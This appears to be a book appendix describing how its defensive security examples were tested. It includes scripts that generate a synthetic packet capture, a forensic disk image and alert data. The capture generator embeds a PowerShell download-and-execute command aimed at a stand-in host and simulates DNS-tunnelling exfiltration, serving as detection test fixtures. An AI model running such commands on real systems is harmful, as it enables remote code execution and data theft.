# Appendix D. How the Examples Were Tested


## Test environment

All runnable examples were executed on 22 and 23 December 2026 on an Ubuntu 24.04 (x86-64) virtual machine, with these versions:

| Tool | Version | Used in |
| --- | --- | --- |
| Python | 3.13 | Every script |
| OpenSSH server | 9.6p1 | Chapter 2 (`sshd -t` and `sshd -T`) |
| nftables | 1.0.9 | Chapters 2, 4, 13, 15 (`nft -c -f` checks; Chapter 15's ruleset was also loaded) |
| auditd | Ubuntu 24.04 package | Chapters 2 and 15 |
| Lynis | 3.0.9 | Chapter 2 |
| rsyslog (with GnuTLS) | 8.2312 | Chapter 5 (`rsyslogd -N1`) |
| Suricata | 7.0.3 | Chapter 7 and Appendix A |
| Scapy | 2.8.0 | Chapter 7 capture generator |
| sigma-cli / pySigma | 4.2.0 / 2.5.0, Splunk backend 3.3.0, Elasticsearch backend 2.3.0 | Chapter 6 and Appendix A |
| yara-python | 4.5.4 | Chapter 8 and Appendix A |
| Bandit / pip-audit | 1.9.4 / 2.10.1 | Chapter 10 |
| Checkov | 3.4.15 | Chapter 11 |
| PowerShell | 7.7.1 | Parser checks of Windows scripts (Chapters 3, 5, 13) |
| The Sleuth Kit, mtools, dosfstools | Ubuntu 24.04 packages | Chapter 14 |
| Volatility 3 | 2.28.2 | Chapter 14 (plugin names only) |

## What "tested" means for each kind of example

- **Scripts** were run against the sample data shown, and the output printed under each listing is the real output, sometimes shortened where marked.
- **Configuration files** were checked with the tool's own syntax checker (`sshd -t`, `nft -c`, `rsyslogd -N1`, `auditctl -R`, XML and YAML parsers), and in several cases loaded and exercised.
- **Detection rules** were tested against synthetic events or captures that should and should not match: Sigma rules with the Chapter 6 test runner and `sigma convert`, Suricata rules over generated packet captures, YARA rules over positive and negative samples.
- **Windows material** (PowerShell scripts, audit policy, Group Policy settings) was checked with the PowerShell parser for syntax but not run, because the test machine ran Linux. These listings are marked "not run here".
- **Cloud material** (Terraform, Kubernetes manifests, CloudTrail records) was checked with Checkov and parsers; nothing was deployed to a cloud account, and the CloudTrail records are synthetic, using AWS's documented example identifiers.
- **Synthetic data** (log files, process events, alerts, findings, incident registers) was generated for the book and contains no real people or organisations. Vulnerability identifiers of the form `EX-2026-0101` are illustrative, not real CVEs.

## Examples by chapter

| Chapter | Examples |
| --- | --- |
| 2 | `10-hardening.conf`, `nftables.conf`, `99-hardening.conf`, `hardening.rules`, `baseline_check.py`, Lynis run |
| 3 | `Test-EndpointBaseline.ps1`, `Export-ADUsers.ps1` (parser only), `ad_account_review.py` |
| 4 | `zones.nft`, `dmarc_check.py` |
| 5 | `60-forward.conf`, `chrony-snippet.conf`, `auth_to_json.py`, `sysmon-snippet.xml`, `audit-policy.ps1` (parser only) |
| 6 | Five Sigma rules, `sigma_mini.py`, `tests.yml`, `run_tests.py`, `bruteforce_detect.py` |
| 7 | `make_pcap.py`, `book.rules`, `beacon_detect.py`, `dns_tunnel_detect.py` |
| 8 | `stack_processes.py`, `linux_persistence_hunt.sh`, `hunting.yar`, `yara_scan.py` |
| 9 | `prioritise.py` |
| 10 | `app_vulnerable.py`, `app_fixed.py`, Bandit and pip-audit runs, `security.yml` (YAML parser only) |
| 11 | Terraform and Kubernetes examples with Checkov, `cloudtrail_triage.py` |
| 12 | `timeline.py` |
| 13 | `quarantine.nft`, `Invoke-Containment.ps1` (parser only), `verify_restore.py`, `ir_metrics.py` |
| 14 | `make_image.sh`, imaging and Sleuth Kit commands, `linux_triage.sh`, `custody.py`, Volatility plugin names |
| 15 | `purple_check.sh`, `lab_isolation_check.py`, `lab_host.nft` |
| 16 | `coverage.py`, `alert_quality.py`, `make_alerts.py` |

## Issues found while testing

Testing changed the book. Among the problems it caught: a Suricata rule whose message described the wrong behaviour (Chapter 7); a persistence hunt whose pattern for `nc` also matched an unrelated `chrony` script (Chapter 8); a `dd` command that silently padded a disk image (Chapter 14); a collection script that hashed its own log before finishing it (Chapter 14); an `ausearch` date format that matched nothing (Chapter 15); a full-path stacking report flooded by per-user installations and a Python address check that treated documentation ranges as private (Appendix A). Each fix is described where it occurs, because the same mistakes are easy to make in real work.

## Listing: `make_pcap.py` (Chapter 7)

This script builds the synthetic capture used in Chapter 7: a beacon, a PowerShell download, DNS tunnelling and background traffic. It uses Scapy and a fixed random seed, so it produces the same 2,068 packets every time.

```python
#!/usr/bin/env python3
"""make_pcap.py: build a synthetic capture for the Chapter 7 examples (lab use only)."""
import base64
import random

from scapy.all import DNS, DNSQR, DNSRR, IP, TCP, UDP, Ether, Raw, wrpcap

random.seed(42)
pkts = []
T0 = 1797930000.0          # 2026-12-22T09:00:00Z
MAC = dict(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")


def add(pkt, t):
    pkt.time = t
    pkts.append(pkt)


def tcp_session(t, cli, cport, srv, sport, request, response):
    """Full TCP session: handshake, one request, one response, FIN."""
    cs, ss = random.randint(1000, 2**31), random.randint(1000, 2**31)
    e = Ether(**MAC)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="S", seq=cs), t)
    add(e / IP(src=srv, dst=cli) / TCP(sport=sport, dport=cport, flags="SA", seq=ss, ack=cs + 1), t + 0.01)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="A", seq=cs + 1, ack=ss + 1), t + 0.02)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="PA", seq=cs + 1, ack=ss + 1) / Raw(request), t + 0.03)
    add(e / IP(src=srv, dst=cli) / TCP(sport=sport, dport=cport, flags="A", seq=ss + 1, ack=cs + 1 + len(request)), t + 0.04)
    add(e / IP(src=srv, dst=cli) / TCP(sport=sport, dport=cport, flags="PA", seq=ss + 1, ack=cs + 1 + len(request)) / Raw(response), t + 0.05)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="A", seq=cs + 1 + len(request), ack=ss + 1 + len(response)), t + 0.06)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="FA", seq=cs + 1 + len(request), ack=ss + 1 + len(response)), t + 0.07)
    add(e / IP(src=srv, dst=cli) / TCP(sport=sport, dport=cport, flags="FA", seq=ss + 1 + len(response), ack=cs + 2 + len(request)), t + 0.08)
    add(e / IP(src=cli, dst=srv) / TCP(sport=cport, dport=sport, flags="A", seq=cs + 2 + len(request), ack=ss + 2 + len(response)), t + 0.09)


def dns(t, cli, name, qtype="A", answer="93.184.215.14"):
    qid = random.randint(1, 65535)
    sport = random.randint(20000, 60000)
    e = Ether(**MAC)
    add(e / IP(src=cli, dst="10.0.20.53") / UDP(sport=sport, dport=53) /
        DNS(id=qid, rd=1, qd=DNSQR(qname=name, qtype=qtype)), t)
    rr = DNSRR(rrname=name, type=qtype, ttl=60, rdata=answer if qtype == "A" else "ok")
    add(e / IP(src="10.0.20.53", dst=cli) / UDP(sport=53, dport=sport) /
        DNS(id=qid, qr=1, rd=1, ra=1, qd=DNSQR(qname=name, qtype=qtype), an=rr), t + 0.02)


def http_get(host, path, ua):
    return (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {ua}\r\nAccept: */*\r\n\r\n").encode()


def http_ok(body):
    return (f"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n"
            f"Content-Length: {len(body)}\r\n\r\n").encode() + body


# 1. Beacon: laptop 10.0.10.25 calls 198.51.100.66 every 60 s (+/- 3 s) for an hour
t = T0 + 300
for _ in range(60):
    tcp_session(t, "10.0.10.25", random.randint(49152, 65000), "198.51.100.66", 8080,
                http_get("198.51.100.66", "/api/v2/status", "Mozilla/5.0"), http_ok(b"{}"))
    t += 60 + random.uniform(-3, 3)

# 2. Normal browsing from the same laptop: irregular sessions to many servers
for i in range(80):
    t = T0 + random.uniform(0, 3900)
    srv = f"93.184.{random.randint(1, 250)}.{random.randint(1, 250)}"
    tcp_session(t, "10.0.10.25", random.randint(49152, 65000), srv, 80,
                http_get(f"site{i}.example", "/", "Mozilla/5.0"), http_ok(b"<html></html>"))

# 2b. A management agent checking in with an internal server every 5 minutes (benign)
for k in range(13):
    tcp_session(T0 + 60 + k * 300, "10.0.10.25", random.randint(49152, 65000), "10.0.20.10", 443,
                b"\x16\x03\x01agent-checkin", b"\x16\x03\x03ok")

# 2c. A person returning to the same news site through the morning (irregular)
for k in range(15):
    tcp_session(T0 + random.uniform(0, 3900), "10.0.10.25", random.randint(49152, 65000), "93.184.1.1", 80,
                http_get("news.example", "/", "Mozilla/5.0"), http_ok(b"<html></html>"))

# 3. PowerShell script fetched over plain HTTP by another laptop
tcp_session(T0 + 1200, "10.0.10.40", 51515, "203.0.113.50", 80,
            http_get("203.0.113.50", "/files/update.ps1", "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.4648"),
            http_ok(b"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/a')"))

# 4. Normal DNS from several clients
for _ in range(150):
    dns(T0 + random.uniform(0, 3600), f"10.0.10.{random.randint(20, 60)}",
        random.choice(["www.example.com", "mail.example.org", "updates.example.net",
                       "cdn.example.com", "login.example.com", "intranet.corp.example"]))

# 5. DNS tunnelling: a file leaves 10.0.10.31 as base32 chunks in TXT queries
secret = bytes(random.getrandbits(8) for _ in range(1200))
chunks = base64.b32encode(secret).decode().rstrip("=").lower()
for n, i in enumerate(range(0, len(chunks), 50)):
    dns(T0 + 2000 + n * 0.5, "10.0.10.31", f"{chunks[i:i + 50]}.{n}.t.exfil-example.net", qtype="TXT")

pkts.sort(key=lambda p: p.time)
wrpcap("lab.pcap", pkts)
print(f"wrote {len(pkts)} packets")
```

## Listing: `make_image.sh` (Chapter 14)

```bash
#!/bin/sh
# make_image.sh: build the small FAT32 "USB stick" image used in Chapter 14 (no root or mounting needed).
set -eu
export MTOOLS_SKIP_CHECK=1 TZ=UTC
rm -f usb.img && mkdir -p content
printf 'Quarterly budget draft\nTotal: 1,204,000\n' > content/budget.txt
printf 'meeting notes - nothing interesting\n' > content/notes.txt
printf 'customer_id,email\n1001,ana@example.com\n1002,ben@example.com\n' > content/customers.csv
touch -d '2026-12-14 16:20:10' content/budget.txt
touch -d '2026-12-18 09:05:42' content/notes.txt
touch -d '2026-12-21 23:47:30' content/customers.csv
dd if=/dev/zero of=usb.img bs=1M count=34 status=none
mkfs.vfat -F 32 -n EVIDENCE -i 4e2a77c1 usb.img >/dev/null
mmd -i usb.img ::/export
mcopy -m -i usb.img content/budget.txt content/notes.txt ::/
mcopy -m -i usb.img content/customers.csv ::/export/
mdel -i usb.img ::/export/customers.csv
```

## Listing: `make_alerts.py` (Chapter 16)

```python
#!/usr/bin/env python3
"""make_alerts.py: generate the synthetic 90-day alert export used in Chapter 16 (seeded, repeatable)."""
import csv
import random
from datetime import datetime, timedelta

random.seed(16)
# rule: (alerts over 90 days, chance an alert is a true positive, median minutes to triage,
#        share of the other alerts that are benign true positives rather than false positives)
PROFILE = {
    "Office Application Spawns a Command Shell": (14, 0.43, 25, 0.3),
    "PowerShell Started With an Encoded Command": (610, 0.02, 6, 0.8),
    "Kerberos Service Ticket Requested With RC4 Encryption": (95, 0.0, 12, 0.9),
    "SSH Brute Force Followed by Successful Login": (6, 0.5, 30, 0.5),
    "Impossible Travel Sign-in": (240, 0.06, 15, 0.25),
    "New Inbox Forwarding Rule to External Domain": (21, 0.33, 18, 0.6),
    "Antivirus Detection Not Cleaned": (48, 0.71, 10, 0.2),
}
start = datetime(2026, 9, 21)
with open("alerts.csv", "w", newline="") as f:
    w = csv.writer(f)
    w.writerow(["alert_id", "created", "rule", "disposition", "triage_minutes"])
    n = 0
    for rule, (count, tp, minutes, benign) in PROFILE.items():
        for _ in range(count):
            n += 1
            when = start + timedelta(minutes=random.randrange(90 * 24 * 60))
            if random.random() < tp:
                disp = "true_positive"
            else:
                disp = "benign_true_positive" if random.random() < benign else "false_positive"
            mins = max(1, int(random.lognormvariate(0, 0.5) * minutes))
            w.writerow([f"AL-{n:05d}", when.isoformat(timespec="minutes"), rule, disp, mins])
print(f"wrote {n} alerts")
```
